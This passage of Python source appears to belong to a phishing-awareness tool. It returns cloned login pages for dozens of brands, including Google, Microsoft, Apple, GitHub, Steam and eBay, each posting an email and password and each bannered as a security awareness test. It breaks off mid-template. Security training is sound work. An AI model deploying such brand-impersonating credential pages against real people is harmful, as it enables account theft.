<style>body{font-family:Arial;background:#00c805;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:40px;width:350px}
.logo{color:#00c805;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}
button{width:100%;padding:12px;background:#00c805;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">Robinhood</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    # Tech company templates
    def _google_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Google</title>
<style>body{font-family:'Google Sans',Roboto,Arial;background:#fff;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border:1px solid #dadce0;border-radius:8px;padding:48px 40px;width:400px}
.logo{text-align:center;color:#4285f4;font-size:24px;margin-bottom:10px}
input{width:100%;padding:13px;margin:10px 0;border:1px solid #dadce0;border-radius:4px;font-size:16px;box-sizing:border-box}
button{width:100%;padding:13px;background:#1a73e8;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:30px;padding:12px;background:#e8f0fe;color:#202124;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo"><h2>Google</h2></div><h2>Sign in</h2>
<form method="POST"><input type="text" name="email" placeholder="Email or phone" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Next</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _microsoft_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Microsoft</title>
<style>body{font-family:'Segoe UI',Arial;background:#f2f2f2;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:4px;padding:44px;width:440px;box-shadow:0 2px 6px rgba(0,0,0,0.1)}
.logo{color:#f25022;font-size:24px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:2px;font-size:15px;box-sizing:border-box}
button{width:100%;padding:12px;background:#0078d4;color:#fff;border:none;border-radius:2px;font-size:15px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:2px}</style></head>
<body><div class="login-box"><div class="logo">Microsoft</div>
<form method="POST"><input type="text" name="email" placeholder="Email, phone, or Skype" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign in</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _apple_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Apple ID</title>
<style>body{font-family:-apple-system,BlinkMacSystemFont,'SF Pro Text';background:#f5f5f7;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:12px;padding:48px;width:400px;box-shadow:0 4px 12px rgba(0,0,0,0.1)}
.logo{color:#000;font-size:40px;text-align:center;margin-bottom:20px}
input{width:100%;padding:14px;margin:10px 0;border:1px solid #ddd;border-radius:8px;font-size:16px;box-sizing:border-box}
button{width:100%;padding:14px;background:#0071e3;color:#fff;border:none;border-radius:8px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo"></div><h2>Sign in with your Apple ID</h2>
<form method="POST"><input type="text" name="email" placeholder="Apple ID" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign in</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _amazon_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Amazon Sign-In</title>
<style>body{font-family:Arial,sans-serif;background:#fff;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border:1px solid #ddd;border-radius:8px;padding:32px;width:350px}
.logo{color:#ff9900;font-size:32px;text-align:center;margin-bottom:20px;font-weight:bold}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #a6a6a6;border-radius:4px;font-size:14px;box-sizing:border-box}
button{width:100%;padding:12px;background:#ff9900;color:#111;border:none;border-radius:8px;font-size:16px;font-weight:bold;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">amazon</div>
<form method="POST"><input type="text" name="email" placeholder="Email or mobile phone number" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _netflix_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Netflix</title>
<style>body{font-family:Helvetica,Arial;background:#141414;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:rgba(0,0,0,0.75);border-radius:4px;padding:60px 68px 40px;width:350px}
.logo{color:#e50914;font-size:40px;text-align:center;margin-bottom:30px;font-weight:bold}
input{width:100%;padding:16px;margin:10px 0;background:#333;border:none;border-radius:4px;color:#fff;font-size:16px;box-sizing:border-box}
button{width:100%;padding:16px;background:#e50914;color:#fff;border:none;border-radius:4px;font-size:16px;font-weight:bold;cursor:pointer;margin-top:20px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">NETFLIX</div>
<form method="POST"><input type="text" name="email" placeholder="Email or phone number" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _spotify_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Spotify</title>
<style>body{font-family:Circular,Helvetica,Arial;background:#121212;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#000;border-radius:8px;padding:48px;width:350px}
.logo{color:#1ed760;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:14px;margin:10px 0;background:#3e3e3e;border:none;border-radius:40px;color:#fff;font-size:16px;box-sizing:border-box}
button{width:100%;padding:14px;background:#1ed760;color:#000;border:none;border-radius:40px;font-size:16px;font-weight:bold;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">Spotify</div>
<form method="POST"><input type="text" name="email" placeholder="Email or username" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _adobe_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Adobe</title>
<style>body{font-family:Arial;background:#ff0000;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#ff0000;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#ff0000;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Adobe</div>
<form method="POST"><input type="text" name="email" placeholder="Email address" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _dropbox_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Dropbox</title>
<style>body{font-family:'Atlas Grotesk',Arial;background:#0061ff;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#0061ff;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#0061ff;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Dropbox</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _github_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>GitHub</title>
<style>body{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Helvetica,Arial;background:#fff;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border:1px solid #d0d7de;border-radius:6px;padding:32px;width:340px}
.logo{color:#24292f;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #d0d7de;border-radius:6px;font-size:14px;box-sizing:border-box}
button{width:100%;padding:12px;background:#2da44e;color:#fff;border:none;border-radius:6px;font-size:16px;font-weight:bold;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:6px}</style></head>
<body><div class="login-box"><div class="logo">GitHub</div>
<form method="POST"><input type="text" name="username" placeholder="Username or email address" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign in</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _gitlab_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>GitLab</title>
<style>body{font-family:Arial;background:#292961;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#292961;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#292961;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">GitLab</div>
<form method="POST"><input type="text" name="username" placeholder="Username or email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign in</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _bitbucket_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Bitbucket</title>
<style>body{font-family:Arial;background:#0052cc;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#0052cc;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#0052cc;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Bitbucket</div>
<form method="POST"><input type="text" name="username" placeholder="Username or email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _cloudflare_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Cloudflare</title>
<style>body{font-family:Arial;background:#f38020;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#f38020;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#f38020;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Cloudflare</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _digitalocean_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>DigitalOcean</title>
<style>body{font-family:Arial;background:#0080ff;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#0080ff;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#0080ff;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">DigitalOcean</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _heroku_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Heroku</title>
<style>body{font-family:Arial;background:#430098;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#430098;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#430098;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Heroku</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _vercel_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Vercel</title>
<style>body{font-family:-apple-system,BlinkMacSystemFont;background:#000;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#000;border:1px solid #333;border-radius:8px;padding:40px;width:350px}
.logo{color:#fff;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;background:#111;border:1px solid #333;color:#fff;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#fff;color:#000;border:none;border-radius:4px;font-size:16px;font-weight:bold;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#1a1a1a;color:#fff;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">▲ Vercel</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Continue</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _netlify_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Netlify</title>
<style>body{font-family:Arial;background:#00c7b7;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#00c7b7;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#00c7b7;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Netlify</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    # Gaming templates
    def _steam_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Steam</title>
<style>body{font-family:Arial;background:#1b2838;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#171a21;border-radius:4px;padding:40px;width:350px}
.logo{color:#66c0f4;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;background:#2a475e;border:none;border-radius:4px;color:#fff;box-sizing:border-box}
button{width:100%;padding:12px;background:#66c0f4;color:#000;border:none;border-radius:4px;font-size:16px;font-weight:bold;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">STEAM</div>
<form method="POST"><input type="text" name="username" placeholder="Username" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _epic_games_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Epic Games</title>
<style>body{font-family:Arial;background:#2a2a2a;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#202020;border-radius:8px;padding:40px;width:350px}
.logo{color:#fff;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;background:#333;border:none;border-radius:4px;color:#fff;box-sizing:border-box}
button{width:100%;padding:12px;background:#0078f2;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Epic Games</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _playstation_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>PlayStation Network</title>
<style>body{font-family:Arial;background:#003791;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#003791;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#003791;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">PlayStation</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _xbox_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Xbox</title>
<style>body{font-family:'Segoe UI',Arial;background:#107c10;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#107c10;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#107c10;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Xbox</div>
<form method="POST"><input type="text" name="email" placeholder="Email, phone, or Skype" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign in</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _nintendo_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Nintendo Account</title>
<style>body{font-family:Arial;background:#e60012;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#e60012;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#e60012;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Nintendo</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _riot_games_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Riot Games</title>
<style>body{font-family:Arial;background:#d32f2f;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#d32f2f;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#d32f2f;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Riot Games</div>
<form method="POST"><input type="text" name="username" placeholder="Username" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _blizzard_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Blizzard</title>
<style>body{font-family:Arial;background:#148eff;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#148eff;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#148eff;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Blizzard</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _ea_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>EA</title>
<style>body{font-family:Arial;background:#ff4747;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#ff4747;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#ff4747;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">EA</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _ubisoft_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Ubisoft</title>
<style>body{font-family:Arial;background:#0070ff;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#0070ff;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#0070ff;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">UBISOFT</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _roblox_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Roblox</title>
<style>body{font-family:Arial;background:#232527;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#232527;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#00a2ff;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">ROBLOX</div>
<form method="POST"><input type="text" name="username" placeholder="Username or email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _minecraft_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Minecraft</title>
<style>body{font-family:Arial;background:#62b47a;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#62b47a;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#3c8527;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">MINECRAFT</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _fortnite_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Fortnite</title>
<style>body{font-family:Arial;background:#2a2a2a;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#1a1a1a;border-radius:8px;padding:40px;width:350px}
.logo{color:#00b8ff;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;background:#333;border:none;border-radius:4px;color:#fff;box-sizing:border-box}
button{width:100%;padding:12px;background:#00b8ff;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">FORTNITE</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    # Shopping templates
    def _ebay_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>eBay</title>
<style>body{font-family:Arial;background:#f5f5f5;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#e53238;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#e53238;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">eBay</div>
<form method="POST"><input type="text" name="username" placeholder="Email or username" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _walmart_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Walmart</title>
<style>body{font-family:Arial;background:#0071ce;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
